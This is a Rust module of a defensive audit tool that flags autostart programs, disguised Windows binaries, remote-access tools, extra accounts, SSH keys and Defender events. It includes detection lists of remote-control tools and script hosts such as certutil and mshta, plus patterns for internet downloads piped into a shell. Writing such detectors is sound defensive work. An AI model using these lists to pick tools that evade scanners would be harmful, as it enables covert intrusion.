//! Signs that something could take control of this computer. They are facts and never a verdict: a
//! program that lets a friend help you looks the same as one that somebody put there to watch you. And
//! this is no virus scanner, so without any sign there can still be something.
use crate::changes::{Snapshot, now_ms};
use crate::held;
use crate::places::{APP, Places, path_key};
use crate::secrets::hide;
use crate::snapshot::list_files;
use crate::ssh;
use crate::system::{ItemKind, Protection, Signature, System, SystemItem, UNKNOWN};
use crate::system::{accounts::ADMINISTRATOR, expand, has_whole_path, is_in_windows_folder};
use crate::system::{split_command, still_so, windows_folder};
use rayon::prelude::*;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::cmp::Reverse;
use std::collections::{BTreeSet, HashMap, HashSet};
use std::fmt::Write;
use std::fs;
use std::io::{ErrorKind, Read};
use std::path::{Component, Path, PathBuf};

/// Those that matter most come first.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub enum Kind {
    /// Microsoft Defender has found something.
    Harmful,
    /// It says that it has removed or blocked it. Who knows what else came along.
    Stopped,
    DefenderOff,
    /// Microsoft Defender was told not to look there.
    LeftOut,
    /// What you trust was changed while something else was installed.
    TrustChanged,
    /// Made to see and use a computer from somewhere else.
    RemoteControl,
    /// Starts by itself, and gets what it runs from the internet or has it scrambled.
    Hidden,
    /// Named like a part of Windows, but it isn't one.
    Disguised,
    /// Starts by itself, and this computer doesn't accept its signature.
    Doubtful,
    /// Starts by itself, and nobody has signed it.
    Unsigned,
    /// Someone else can sign in.
    Account,
    /// Whoever has the other half of this key can sign in from somewhere else.
    Key,
}

#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub struct Sign {
    pub kind: Kind,
    /// What people would call it.
    pub name: String,
    /// A file in most cases. For a hidden one it is the command, and for an account what it may do.
    pub place: String,
    /// Who has signed the file.
    pub signer: Option<String>,
    /// Tells another file or command with the same name from this one, if there is no signer to do so.
    /// For what Microsoft Defender says, it is the time.
    pub mark: Option<String>,
}

/// Something that starts without anyone asking for it.
#[derive(Debug)]
pub struct Start {
    pub item: SystemItem,
    pub runs: Runs,
    pub signature: Signature,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Runs {
    /// The program, or the script if the program only runs other things.
    File(PathBuf),
    /// It isn't there any more.
    Missing(PathBuf),
    /// The whole command.
    Hidden(String),
    Unknown,
}

/// A look at the whole computer.
pub struct Look {
    pub signs: Vec<Sign>,
    pub starts: Vec<Start>,
    /// What we couldn't look at.
    pub unread: BTreeSet<ItemKind>,
    /// A file with keys that we couldn't read.
    pub closed: Vec<PathBuf>,
    /// Whether we could read what Microsoft Defender has found. Always true on other systems.
    pub knows_defender: bool,
    /// Folders and files that we couldn't open, and disks that would have taken too long.
    pub unreadable: usize,
    pub too_slow: Vec<PathBuf>,
    /// Without admin rights, there are things that a system doesn't even tell us about.
    pub is_admin: bool,
}

impl Look {
    /// How many start by themselves without us knowing what that is, or who has signed it.
    pub fn unclear(&self) -> usize {
        self.starts
            .iter()
            .filter(|start| start.is_unclear())
            .count()
    }
}

impl Start {
    pub fn is_unclear(&self) -> bool {
        match self.runs {
            Runs::Unknown => true,
            // Only Windows has signatures that we can look at.
            Runs::File(_) => cfg!(windows) && self.signature == Signature::Unknown,
            Runs::Missing(_) | Runs::Hidden(_) => false,
        }
    }
}

/// What Microsoft Defender said longer ago isn't news.
const A_MONTH_MS: i64 = 30 * 24 * 60 * 60 * 1000;

/// `is_known` says which signs you trust. They come back in the second list.
pub fn check(
    places: &Places,
    system: &dyn System,
    is_known: &dyn Fn(&Sign) -> bool,
) -> anyhow::Result<(Look, Vec<Sign>)> {
    let ((state, tasks), files) = rayon::join(
        || rayon::join(|| system.read(), || system.commands_of_tasks()),
        || list_files(places),
    );
    let state = state?;
    // All of them are unclear then.
    let starts = system.starts(&state, &tasks.unwrap_or_default());
    let starts = look_into(starts, system);
    let mut signs: Vec<Sign> = starts.iter().filter_map(sign_of).collect();
    let stand_out = files
        .entries
        .par_iter()
        .filter(|(path, _)| stands_out(path));
    let stand_out: Vec<&PathBuf> = stand_out.map(|(path, _)| path).collect();
    signs.extend(signs_in(&stand_out, system));
    signs.extend(state.items.iter().filter_map(installed));
    let you = system.you();
    let is_you = |item: &&SystemItem| you.iter().any(|you| you.eq_ignore_ascii_case(&item.id));
    let accounts = state
        .items
        .iter()
        .filter(|item| item.kind == ItemKind::Account);
    signs.extend(accounts.filter(|item| !is_you(item)).map(can_sign_in));
    let (keys, closed) = ssh::keys_to_sign_in(places);
    signs.extend(keys.into_iter().map(|(file, line)| Sign {
        kind: Kind::Key,
        mark: Some(mark_of(line.as_bytes())),
        name: line,
        place: file.to_string_lossy().into_owned(),
        signer: None,
    }));
    let events = system.protection(A_MONTH_MS);
    let knows_defender = events.is_some();
    let events = still_so(events.unwrap_or_default());
    signs.extend(events.into_iter().filter_map(from_defender));
    // Before several signs become one, or what you trust could stand in front of something else.
    let (known, signs) = signs.into_iter().partition(|sign| is_known(sign));
    let look = Look {
        signs: tidy(signs),
        starts,
        unread: state.unread,
        closed,
        knows_defender,
        unreadable: files.unreadable.len(),
        too_slow: files.too_slow,
        is_admin: system.is_admin(),
    };
    Ok((look, tidy(known)))
}

/// The signs that weren't there before an install. New keys for SSH have their own place in a receipt.
pub fn since(
    before: &Snapshot,
    after: &Snapshot,
    started_ms: i64,
    system: &dyn System,
) -> Vec<Sign> {
    let mut skip = &before.system.unread | &after.system.unread;
    if before.admin != after.admin {
        // Windows shows some tasks to administrators only.
        skip.insert(ItemKind::ScheduledTask);
    }
    let news = News {
        shots: [before, after],
        known: before
            .system
            .items
            .iter()
            .map(|item| ((item.kind, item.id.as_str()), item.value.as_str()))
            .collect(),
        system,
    };
    let is_new = |item: &SystemItem| !skip.contains(&item.kind) && news.is_new(item);
    let new_items = || after.system.items.iter().filter(|item| is_new(item));
    let new: HashSet<(ItemKind, &str)> = new_items()
        .map(|item| (item.kind, item.id.as_str()))
        .collect();
    let starts = system.starts(&after.system, &after.tasks).into_iter();
    // What is in the startup folder of Windows is only a file, and not in the list of the system.
    let is_file = |item: &SystemItem| {
        cfg!(windows) && item.kind == ItemKind::Startup && has_whole_path(&item.id)
    };
    let starts = starts.filter(|item| match is_file(item) {
        true => news.is_new_file(Path::new(&item.id)),
        false => new.contains(&(item.kind, item.id.as_str())),
    });
    let starts = look_into(starts.collect(), system);
    let mut signs: Vec<Sign> = starts.iter().filter_map(sign_of).collect();
    let files = after.files.entries.par_iter().map(|(path, _)| path);
    let files = files.filter(|path| stands_out(path) && news.is_new_file(path));
    signs.extend(signs_in(&files.collect::<Vec<_>>(), system));
    signs.extend(new_items().filter_map(installed));
    let accounts = new_items().filter(|item| item.kind == ItemKind::Account);
    signs.extend(accounts.map(can_sign_in));
    let events = system.protection(now_ms() - started_ms);
    if events.is_none() {
        eprintln!("{APP}: couldn't find out whether Microsoft Defender has found something");
    }
    signs.extend(events.into_iter().flatten().filter_map(from_defender));
    tidy(signs)
}

struct News<'a> {
    /// The computer before and after.
    shots: [&'a Snapshot; 2],
    /// What the first look knows about each item.
    known: HashMap<(ItemKind, &'a str), &'a str>,
    system: &'a dyn System,
}

impl News<'_> {
    fn is_new(&self, item: &SystemItem) -> bool {
        let [before, after] = self.shots;
        match self.known.get(&(item.kind, item.id.as_str())) {
            None => before.system.looked_for(item),
            Some(_) if item.kind == ItemKind::ScheduledTask => {
                // Older versions didn't write down what a task runs.
                let [old, new] = [before, after].map(|shot| shot.tasks.get(&item.id));
                old.is_some() && new.is_some() && old != new
            }
            // It is all in a file then.
            Some(value) if value.is_empty() && item.value.is_empty() => {
                let files = files_of(item, self.system);
                files.iter().any(|file| self.is_new_file(file))
            }
            Some(value) => ![*value, &item.value].contains(&UNKNOWN) && *value != item.value,
        }
    }

    /// Also if it has another size or date now.
    fn is_new_file(&self, path: &Path) -> bool {
        let [before, after] = self.shots.map(|shot| shot.files.entries.get(path));
        // If only the settings were looked at, all files would be new.
        !self.shots[0].files.entries.is_empty() && after.is_some() && before != after
    }
}

/// One sign for each thing, those that matter most first.
fn tidy(mut signs: Vec<Sign>) -> Vec<Sign> {
    signs.sort();
    let mut seen: BTreeSet<[Option<String>; 4]> = BTreeSet::new();
    let mut tools: BTreeSet<String> = BTreeSet::new();
    // A program is often installed, in a folder with several files, and starts by itself as well.
    let has_file = |sign: &Sign| sign.signer.is_some() || sign.mark.is_some();
    let last_find = |sign: &Sign| sign.is_found_file().then(|| Reverse(sign.mark.clone()));
    signs.sort_by_key(|sign| (sign.kind, !has_file(sign), last_find(sign)));
    signs.retain(|sign| {
        let name = format!("{:?} {}", sign.kind, sign.name);
        let place = Path::new(&sign.place);
        let is_tool = sign.kind == Kind::RemoteControl;
        let is_first = is_tool && tools.insert(sign.name.clone());
        // Files in one folder only belong together if the same people have signed them.
        let place = match is_tool && sign.signer.is_some() {
            true => place.parent().map(path_key),
            false => Some(path_key(place)),
        };
        let mark = sign.mark.clone().filter(|_| !sign.is_found_file());
        seen.insert([Some(name), place, sign.signer.clone(), mark])
            && (!is_tool || is_first || has_file(sign))
    });
    signs
}

fn look_into(items: Vec<SystemItem>, system: &dyn System) -> Vec<Start> {
    // Each command is one of its own.
    let all = items.into_par_iter().flat_map_iter(|item| {
        let all = what_starts(&item, system).into_iter();
        all.map(move |runs| (item.clone(), runs))
    });
    let (items, runs): (Vec<SystemItem>, Vec<Runs>) = all.unzip();
    let files: BTreeSet<&PathBuf> = runs
        .iter()
        .filter_map(|runs| match runs {
            Runs::File(file) => Some(file),
            _ => None,
        })
        .collect();
    let signed = files
        .into_par_iter()
        .map(|file| (file.clone(), system.signature(file)));
    let signed: HashMap<PathBuf, Signature> = signed.collect();
    let start = |(item, runs): (SystemItem, Runs)| {
        let signature = match &runs {
            Runs::File(file) => signed[file].clone(),
            _ => Signature::Unknown,
        };
        Start {
            item,
            runs,
            signature,
        }
    };
    items.into_iter().zip(runs).map(start).collect()
}

fn signs_in(files: &[&PathBuf], system: &dyn System) -> Vec<Sign> {
    let signs = files
        .par_iter()
        .filter_map(|file| about(file, &system.signature(file), None));
    signs.collect()
}

fn sign_of(start: &Start) -> Option<Sign> {
    let name = short_name(&start.item);
    match &start.runs {
        Runs::File(file) => about(file, &start.signature, Some(name)),
        Runs::Hidden(command) => Some(Sign {
            kind: Kind::Hidden,
            name: hide(name),
            place: hide(command).chars().take(MOST_SHOWN).collect(),
            signer: None,
            mark: Some(mark_of(command.as_bytes())),
        }),
        Runs::Missing(_) => None,
        Runs::Unknown => Some(Sign {
            kind: Kind::RemoteControl,
            name: remote_tool(name)?.into(),
            place: String::new(),
            signer: None,
            mark: None,
        }),
    }
}

/// `starts_as` is there if it starts by itself.
fn about(file: &Path, signature: &Signature, starts_as: Option<&str>) -> Option<Sign> {
    let name = file.file_name()?.to_string_lossy();
    let signer = match signature {
        Signature::By(name) => Some(name.clone()),
        _ => None,
    };
    // Someone could have given it another name.
    let names = [Some(&*name), starts_as, signer.as_deref()];
    let tool = names.into_iter().flatten().find_map(remote_tool);
    let (kind, name) = if let Some(tool) = tool {
        (Kind::RemoteControl, tool.into())
    } else if is_disguised(file, signature) {
        (Kind::Disguised, name.into_owned())
    } else if starts_as.is_some() && *signature == Signature::Nobody {
        (Kind::Unsigned, name.into_owned())
    } else if starts_as.is_some() && *signature == Signature::Doubtful {
        (Kind::Doubtful, name.into_owned())
    } else {
        return None;
    };
    Some(Sign {
        kind,
        name,
        place: file.to_string_lossy().into_owned(),
        mark: if signer.is_none() {
            mark_of_file(file)
        } else {
            None
        },
        signer,
    })
}

fn installed(item: &SystemItem) -> Option<Sign> {
    let (name, folder) = match item.kind {
        ItemKind::InstalledProgram => (item.program_name(), item.program_folder()),
        ItemKind::Package => (item.id.split_once(':')?.1, None),
        _ => return None,
    };
    let folder = folder.unwrap_or_default().trim().trim_matches('"');
    Some(Sign {
        kind: Kind::RemoteControl,
        name: remote_tool(name)?.into(),
        place: folder.into(),
        signer: None,
        mark: None,
    })
}

fn can_sign_in(account: &SystemItem) -> Sign {
    Sign {
        kind: Kind::Account,
        name: account.id.clone(),
        place: account.value.clone(),
        signer: None,
        mark: None,
    }
}

/// What you trust isn't what it was before an install.
pub fn trust_changed() -> Sign {
    Sign {
        kind: Kind::TrustChanged,
        name: String::new(),
        place: String::new(),
        signer: None,
        mark: None,
    }
}

fn from_defender(event: Protection) -> Option<Sign> {
    let (kind, name, place, when) = match event {
        Protection::Found {
            name,
            place,
            stopped,
            when,
        } => match stopped {
            true => (Kind::Stopped, name, place, Some(when)),
            false => (Kind::Harmful, name, place, Some(when)),
        },
        Protection::LeavesOut(place) => (Kind::LeftOut, String::new(), place, None),
        Protection::TurnedOff(when) => {
            (Kind::DefenderOff, String::new(), String::new(), Some(when))
        }
        Protection::TurnedOn | Protection::LooksAt(_) => return None,
    };
    Some(Sign {
        kind,
        name,
        place,
        signer: None,
        mark: when,
    })
}

impl Sign {
    pub fn is_admin(&self) -> bool {
        self.kind == Kind::Account && self.place == ADMINISTRATOR
    }

    /// Whether this is about exactly the same thing.
    pub fn is_same(&self, other: &Sign) -> bool {
        let key = |sign: &Sign| path_key(Path::new(&sign.place));
        self.kind == other.kind
            && self.name == other.name
            && key(self) == key(other)
            && self.signer == other.signer
            && (self.mark == other.mark || self.is_found_file() && self.mark > other.mark)
    }

    /// Whether Microsoft Defender means a file. It can find the same one again and again, and then only the
    /// last time counts. Each command is one of its own.
    fn is_found_file(&self) -> bool {
        [Kind::Harmful, Kind::Stopped].contains(&self.kind) && has_whole_path(&self.place)
    }
}

/// What people can find it by.
pub fn short_name(item: &SystemItem) -> &str {
    if item.id.contains("cron ") {
        return &item.id;
    }
    let name = item.id.strip_prefix("user:").unwrap_or(&item.id);
    let name = name.rsplit(['/', '\\']).next().unwrap_or(name);
    let mut ends = [".plist", ".service", ".lnk"].iter();
    ends.find_map(|end| name.strip_suffix(end)).unwrap_or(name)
}

pub fn mark_of(bytes: &[u8]) -> String {
    in_letters(&Sha256::digest(bytes))
}

/// Of a huge one, the beginning and the length have to do.
fn mark_of_file(path: &Path) -> Option<String> {
    const MOST: u64 = 1 << 30;
    let file = held::open_plain(path).ok()?;
    let length = file.metadata().ok()?.len();
    let (mut file, mut all) = (file.take(MOST), Sha256::new());
    let mut part = vec![0; 1 << 16];
    loop {
        match file.read(&mut part).ok()? {
            0 => break,
            length => all.update(&part[..length]),
        }
    }
    let mark = in_letters(&all.finalize());
    Some(match length > MOST {
        true => format!("{mark} {length}"),
        false => mark,
    })
}

fn in_letters(bytes: &[u8]) -> String {
    bytes.iter().fold(String::new(), |mut text, byte| {
        let _ = write!(text, "{byte:02x}");
        text
    })
}

/// Programs that are made to see and use a computer from somewhere else, and how their files, services
/// and signers begin. Only what has no other use: thieves like to install these, because no virus
/// scanner minds them.
const REMOTE_TOOLS: &[(&str, &[&str])] = &[
    ("Action1", &["action1"]),
    ("Ammyy Admin", &["ammyy"]),
    ("AnyDesk", &["anydesk"]),
    ("Atera", &["atera"]),
    ("BeyondTrust Remote Support", &["bomgar"]),
    (
        "Chrome Remote Desktop",
        &["chromeremotedesktop", "chromoting", "remotinghost"],
    ),
    ("DWService", &["dwagent", "dwagsvc", "dwservice"]),
    ("FleetDeck", &["fleetdeck"]),
    (
        "GoTo Resolve",
        &["gotoassist", "gotoresolve", "logmeinresolve"],
    ),
    ("HopToDesk", &["hoptodesk"]),
    ("ISL Online", &["islalwayson", "isllight", "islonline"]),
    (
        "LogMeIn",
        &[
            "lmirescue",
            "logmeinclient",
            "logmeinguardian",
            "logmeinrescue",
        ],
    ),
    ("MeshCentral", &["meshagent", "meshcentral"]),
    ("NetSupport Manager", &["netsupport"]),
    ("NinjaOne", &["ninjaone", "ninjarmm"]),
    ("Pulseway", &["pulseway"]),
    ("Radmin", &["radmin", "rserver3"]),
    ("RemotePC", &["remotepc"]),
    ("Remote Utilities", &["remoteutilities", "rutserv"]),
    ("RustDesk", &["rustdesk"]),
    ("ScreenConnect", &["connectwise", "screenconnect"]),
    ("SimpleHelp", &["simplehelp"]),
    ("Splashtop", &["splashtop"]),
    ("Supremo", &["supremo"]),
    ("Syncro", &["syncrolive", "syncromsp", "syncroservice"]),
    ("Tactical RMM", &["tacticalrmm"]),
    ("TeamViewer", &["teamviewer"]),
    ("UltraViewer", &["ultraviewer"]),
    (
        "VNC",
        &[
            "realvnc",
            "tightvnc",
            "tigervncs",
            "tvnserver",
            "ultravnc",
            "vncserver",
            "winvnc",
            "x0vnc",
            "x11vnc",
        ],
    ),
    ("Zoho Assist", &["zohoassist"]),
];

fn remote_tool(name: &str) -> Option<&'static str> {
    // `com.demo.AnyDesk.Helper` has it in the middle.
    let parts = std::iter::once(name).chain(name.split('.'));
    let plain = |part: &str| -> String {
        let letters = part.chars().filter(|c| c.is_alphanumeric());
        letters.flat_map(char::to_lowercase).collect()
    };
    let is_it = |part: &str| {
        let mut tools = REMOTE_TOOLS.iter();
        // `Radmin VPN` and `RealVNC Viewer` let nobody in.
        let is_other = |rest: &str| ["viewer", "vpn"].iter().any(|end| rest.contains(end));
        let is_one = |start: &&str| {
            let rest = part.strip_prefix(*start);
            rest.is_some_and(|rest| !is_other(rest))
        };
        let found = tools.find(|(_, starts)| starts.iter().any(&is_one));
        found.map(|(name, _)| *name)
    };
    parts.map(plain).find_map(|part| is_it(&part))
}

/// Programs that only Windows has. Each is in its folder, and Microsoft has signed it.
const PARTS_OF_WINDOWS: &[&str] = &[
    "applicationframehost",
    "audiodg",
    "backgroundtaskhost",
    "conhost",
    "csrss",
    "ctfmon",
    "dllhost",
    "dwm",
    "explorer",
    "fontdrvhost",
    "logonui",
    "lsass",
    "msmpeng",
    "rundll32",
    "runtimebroker",
    "searchhost",
    "searchindexer",
    "securityhealthservice",
    "securityhealthsystray",
    "services",
    "shellexperiencehost",
    "sihost",
    "smartscreen",
    "smss",
    "spoolsv",
    "startmenuexperiencehost",
    "svchost",
    "taskhostw",
    "taskmgr",
    "textinputhost",
    "userinit",
    "wininit",
    "winlogon",
    "wmiprvse",
    "wudfhost",
];

fn is_named_like_windows(file: &Path) -> bool {
    let has_ending = file
        .extension()
        .is_some_and(|end| end.eq_ignore_ascii_case("exe"));
    has_ending && PARTS_OF_WINDOWS.contains(&stem(file).as_str())
}

fn is_disguised(file: &Path, signature: &Signature) -> bool {
    let is_from_microsoft = match signature {
        Signature::By(name) => name.starts_with("Microsoft "),
        Signature::Nobody | Signature::Doubtful => false,
        Signature::Unknown => return false,
    };
    !is_from_microsoft
        && is_named_like_windows(file)
        && !is_in_windows_folder(&file.to_string_lossy())
}

/// Whether the name alone is a reason to look closer. This is asked for every file.
fn stands_out(file: &Path) -> bool {
    let Some(ending) = file.extension() else {
        return false;
    };
    let is_program = ["app", "exe"]
        .iter()
        .any(|end| ending.eq_ignore_ascii_case(end));
    is_program
        && (is_named_like_windows(file)
            || remote_tool(&file.file_name().unwrap_or_default().to_string_lossy()).is_some())
}

fn stem(file: &Path) -> String {
    let name = file.file_stem().unwrap_or_default().to_string_lossy();
    name.to_lowercase()
}

/// These run something else. Whose signature they have says nothing about that. Without the number that
/// some have at the end.
const RUN_OTHERS: &[&str] = &[
    "ash",
    "autohotkey",
    "autoit",
    "bash",
    "bitsadmin",
    "bun",
    "certutil",
    "cmd",
    "conhost",
    "cscript",
    "dash",
    "deno",
    "env",
    "fish",
    "forfiles",
    "installutil",
    "java",
    "javaw",
    "ksh",
    "msbuild",
    "mshta",
    "msiexec",
    "node",
    "nohup",
    "osascript",
    "perl",
    "php",
    "powershell",
    "pwsh",
    "py",
    "python",
    "pythonw",
    "pyw",
    "regsvr",
    "ruby",
    "rundll",
    "sh",
    "wscript",
    "zsh",
];

fn runs_others(program: &Path) -> bool {
    let name = stem(program);
    let name = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    RUN_OTHERS.contains(&name)
}

/// Nobody writes a command this long.
const MOST_LETTERS: usize = 8192;
/// More than this of a command isn't kept.
const MOST_SHOWN: usize = 1000;

/// One for each command, and at least one.
fn what_starts(item: &SystemItem, system: &dyn System) -> Vec<Runs> {
    if item.value == UNKNOWN {
        return vec![Runs::Unknown];
    }
    if !item.value.is_empty() {
        return vec![what_runs(&item.value)];
    }
    let files = files_of(item, system).into_iter();
    let mut all: Vec<Runs> = files
        .filter_map(|file| text_of(&file))
        .flat_map(|text| commands_in(&text))
        .map(|command| what_runs(&command))
        .collect();
    if all.is_empty() {
        all.push(Runs::Unknown);
    }
    all
}

/// The files for launchd or systemd that say what this runs.
fn files_of(item: &SystemItem, system: &dyn System) -> Vec<PathBuf> {
    match item.kind {
        ItemKind::Startup => vec![PathBuf::from(&item.id)],
        ItemKind::Service => system.package_files(item),
        _ => Vec::new(),
    }
}

fn text_of(file: &Path) -> Option<String> {
    let bytes = held::read_plain(file, 1 << 20).ok()?;
    // A second way to write such a file, which only a program of macOS can read.
    if cfg!(target_os = "macos") && bytes.starts_with(b"bplist") {
        let done = std::process::Command::new("/usr/bin/plutil")
            .args(["-convert", "xml1", "-o", "-", "--"])
            .arg(file)
            .output();
        return String::from_utf8(done.ok()?.stdout).ok();
    }
    String::from_utf8(bytes).ok()
}

/// What a file for launchd or systemd starts.
fn commands_in(text: &str) -> Vec<String> {
    let one = command_of_launchd(text).into_iter();
    one.chain(commands_of_systemd(text)).collect()
}

fn commands_of_systemd(text: &str) -> Vec<String> {
    const RUN: [&str; 4] = [
        "ExecStart",
        "ExecStartPre",
        "ExecStartPost",
        "ExecCondition",
    ];
    // A line can go on in the next one.
    let text = text.replace("\\\r\n", " ").replace("\\\n", " ");
    let lines = text.lines().filter_map(|line| line.split_once('='));
    let commands = lines.filter(|(key, _)| RUN.contains(&key.trim()));
    let commands = commands.map(|(_, command)| {
        let command = command.trim();
        command.trim_start_matches(['-', '@', '+', '!', ':', '|'])
    });
    commands
        .filter(|command| !command.is_empty())
        .map(str::to_string)
        .collect()
}

/// `Program` is what runs, and `ProgramArguments` begins with the name that it is given.
fn command_of_launchd(text: &str) -> Option<String> {
    let after = |key: &str| Some(text.split_once(&format!("<key>{key}</key>"))?.1);
    let words = |part: &str| -> Vec<String> {
        let words = part.split("<string>").skip(1);
        let words = words.map(|word| word.split("</string>").next().unwrap_or_default());
        words
            .map(|word| {
                let word = word.replace("&lt;", "<").replace("&gt;", ">");
                word.replace("&quot;", "\"").replace("&amp;", "&")
            })
            .collect()
    };
    let program = after("Program").and_then(|rest| words(rest).into_iter().next());
    let all = after("ProgramArguments").and_then(|rest| rest.split("</array>").next());
    let mut all = all.map(words).unwrap_or_default();
    match program {
        Some(program) if all.is_empty() => all.push(program),
        Some(program) => all[0] = program,
        None => {}
    }
    let quoted = |word: &String| match word.contains(char::is_whitespace) {
        true => format!("\"{word}\""),
        false => word.clone(),
    };
    (!all.is_empty()).then(|| all.iter().map(quoted).collect::<Vec<_>>().join(" "))
}

fn what_runs(command: &str) -> Runs {
    if command.len() > MOST_LETTERS {
        return Runs::Hidden(command.into());
    }
    let whole = expand(command);
    // Longer ways to write the same path.
    let root = if cfg!(windows) { "" } else { "/" };
    let plain = whole
        .replace(r"\\?\", "")
        .replace(r"\??\", "")
        .replace("file:///", root);
    let plain = plain.trim();
    if is_piped_into_a_shell(plain) {
        return Runs::Hidden(whole);
    }
    let (found, program, rest) = first_program(plain);
    if runs_others(found.as_deref().unwrap_or(Path::new(&program))) && !rest.is_empty() {
        return match file_in(&rest) {
            Some(file) => Runs::File(file),
            None if rest.contains("://") || has_scrambled_text(&rest) => Runs::Hidden(whole),
            None => Runs::Unknown,
        };
    }
    match found {
        Some(file) => Runs::File(file),
        None if is_missing(&program) => Runs::Missing(program.into()),
        None => Runs::Unknown,
    }
}

/// Not being allowed to look isn't the same.
fn is_missing(program: &str) -> bool {
    let is_gone = |path: &Path| {
        let error = fs::metadata(path).err().map(|error| error.kind());
        [ErrorKind::NotFound, ErrorKind::NotADirectory]
            .map(Some)
            .contains(&error)
    };
    has_whole_path(program) && !is_on_a_network(program) && is_gone(&without_dots(program))
}

/// The file that this starts, what the command calls it, and the rest. Without quotes, a path with
/// spaces can end at any of them, and Windows takes the first one that is there.
fn first_program(command: &str) -> (Option<PathBuf>, String, String) {
    if let Some(after) = command.strip_prefix('"') {
        let (program, rest) = after.split_once('"').unwrap_or((after, ""));
        return (there(program), program.into(), rest.trim().into());
    }
    let most = if has_path(command) { 20 } else { 1 };
    let ends = command.match_indices(char::is_whitespace).map(|(at, _)| at);
    for end in ends.chain([command.len()]).take(most) {
        if let Some(file) = there(&command[..end]) {
            let rest = command[end..].trim();
            return (Some(file), command[..end].into(), rest.into());
        }
    }
    let (program, rest) = split_command(command);
    (None, program, rest)
}

fn has_path(command: &str) -> bool {
    has_whole_path(command) || is_in_windows_folder(command)
}

/// The first file that these words name, except for programs that only run others or get something from
/// the internet.
fn file_in(words: &str) -> Option<PathBuf> {
    /// Looking for each word takes a moment.
    const MOST_WORDS: usize = 100;
    let ends_word = |c: char| c.is_whitespace() || ",;()=&".contains(c);
    let is_other = |file: &PathBuf| !runs_others(file) && !["curl", "wget"].contains(&&*stem(file));
    let mut left = MOST_WORDS;
    for piece in words.split(['"', '\'']) {
        let starts = piece.char_indices().filter(|(at, letter)| {
            let before = piece[..*at].chars().next_back();
            !ends_word(*letter) && before.is_none_or(ends_word)
        });
        for (start, _) in starts {
            let rest = &piece[start..];
            let word = rest.split(ends_word).next().unwrap_or_default();
            // `timeout` is also the name of a program, but nobody means that one here.
            if !has_path(rest) && Path::new(word).extension().is_none() {
                continue;
            }
            left = left.checked_sub(1)?;
            let ends = rest.char_indices().filter(|(_, letter)| ends_word(*letter));
            let most = if has_whole_path(rest) { 12 } else { 1 };
            let ends = ends.map(|(at, _)| at).chain([rest.len()]).take(most);
            let mut files = ends.filter_map(|end| there(&rest[..end]));
            if let Some(file) = files.find(is_other) {
                return Some(file);
            }
        }
    }
    None
}

/// Only looking could take long there.
fn is_on_a_network(path: &str) -> bool {
    path.starts_with(r"\\") || path.starts_with("//")
}

/// Windows takes the way back before it looks, so `C:\Nothing\..\x.exe` is `C:\x.exe`.
fn without_dots(path: &str) -> PathBuf {
    if !cfg!(windows) {
        return path.into();
    }
    let mut plain = PathBuf::new();
    for part in Path::new(path).components() {
        match part {
            Component::ParentDir => {
                plain.pop();
            }
            _ => plain.push(part),
        }
    }
    plain
}

/// The whole path of this file, if it exists. Windows writes many of its own without the first part, and
/// also finds a program without its ending.
fn there(text: &str) -> Option<PathBuf> {
    let text = text.trim();
    if text.is_empty() || is_on_a_network(text) {
        return None;
    }
    let find = |file: PathBuf| {
        let with_ending = (cfg!(windows) && file.extension().is_none())
            .then(|| PathBuf::from(format!("{}.exe", file.display())));
        let mut files = [Some(file), with_ending].into_iter().flatten();
        files.find(|file| file.is_absolute() && file.is_file())
    };
    if has_whole_path(text) {
        return find(without_dots(text));
    }
    let windows = PathBuf::from(windows_folder());
    if is_in_windows_folder(text) {
        let below = text.trim_start_matches('\\');
        let below = match below.get(..11) {
            Some(start) if start.eq_ignore_ascii_case(r"systemroot\") => &below[11..],
            _ => below,
        };
        return find(windows.join(below));
    }
    if text.contains(['/', '\\']) {
        return None;
    }
    let path = std::env::var_os("PATH").unwrap_or_default();
    let mut folders = [windows.join("System32"), windows]
        .into_iter()
        .chain(std::env::split_paths(&path));
    folders.find_map(|folder| find(folder.join(text)))
}

/// Whether something from the internet goes right into a program that runs it.
fn is_piped_into_a_shell(command: &str) -> bool {
    let is_shell = |part: &str| {
        // As in `| env bash`, and with a path that has spaces in it.
        let mut words = part.split_whitespace().take(4);
        words.any(|word| runs_others(Path::new(word.trim_matches(['"', '\'', '(', ')']))))
    };
    let (mut has_address, mut parts) = (false, command.split('|'));
    parts.any(|part| {
        let is_one = has_address && is_shell(part);
        has_address |= part.contains("://");
        is_one
    })
}

/// Nobody writes words this long, but text that was made unreadable looks like it.
fn has_scrambled_text(words: &str) -> bool {
    const LONG: usize = 60;
    let is_letter = |c: char| c.is_ascii_alphanumeric() || "+/=".contains(c);
    words
        .split(|c| !is_letter(c))
        .any(|word| word.len() >= LONG && !word.starts_with('/'))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::system::accounts::account;
    use crate::test_pc::Pc;

    fn item(kind: ItemKind, id: &str, value: &str) -> SystemItem {
        SystemItem {
            kind,
            id: id.into(),
            value: value.into(),
        }
    }

    impl Pc {
        fn add(&self, new: SystemItem) {
            let mut state = self.system.read().unwrap();
            state
                .items
                .retain(|item| (item.kind, &item.id) != (new.kind, &new.id));
            state.items.insert(new);
            self.system.write(&state).unwrap();
        }

        /// A program that starts when you sign in, and who has signed it.
        fn starts(&self, name: &str, file: &str, by: Option<&str>) {
            self.write(file, "a program");
            let path = self.path(file);
            self.system.sign(&path, by).unwrap();
            let command = format!("\"{}\" --quiet", path.display());
            self.add(item(ItemKind::Startup, name, &command));
        }

        fn look(&self) -> Look {
            check(&self.places, &self.system, &|_| false).unwrap().0
        }

        fn found(&self) -> Vec<(Kind, String)> {
            kinds(self.look().signs)
        }
    }

    fn kinds(signs: Vec<Sign>) -> Vec<(Kind, String)> {
        let signs = signs.into_iter();
        signs.map(|sign| (sign.kind, sign.name)).collect()
    }

    #[test]
    fn only_what_nobody_signed_is_a_sign() {
        let pc = Pc::new();
        assert_eq!(pc.found(), []);
        pc.starts("Good", "home/.good/good.exe", Some("Good Inc."));
        assert_eq!(pc.found(), []);
        pc.starts("Demo", "home/.demo/demo.exe", None);
        assert_eq!(pc.found(), [(Kind::Unsigned, "demo.exe".into())]);
        let look = pc.look();
        let sign = &look.signs[0];
        assert_eq!(Path::new(&sign.place), pc.path("home/.demo/demo.exe"));
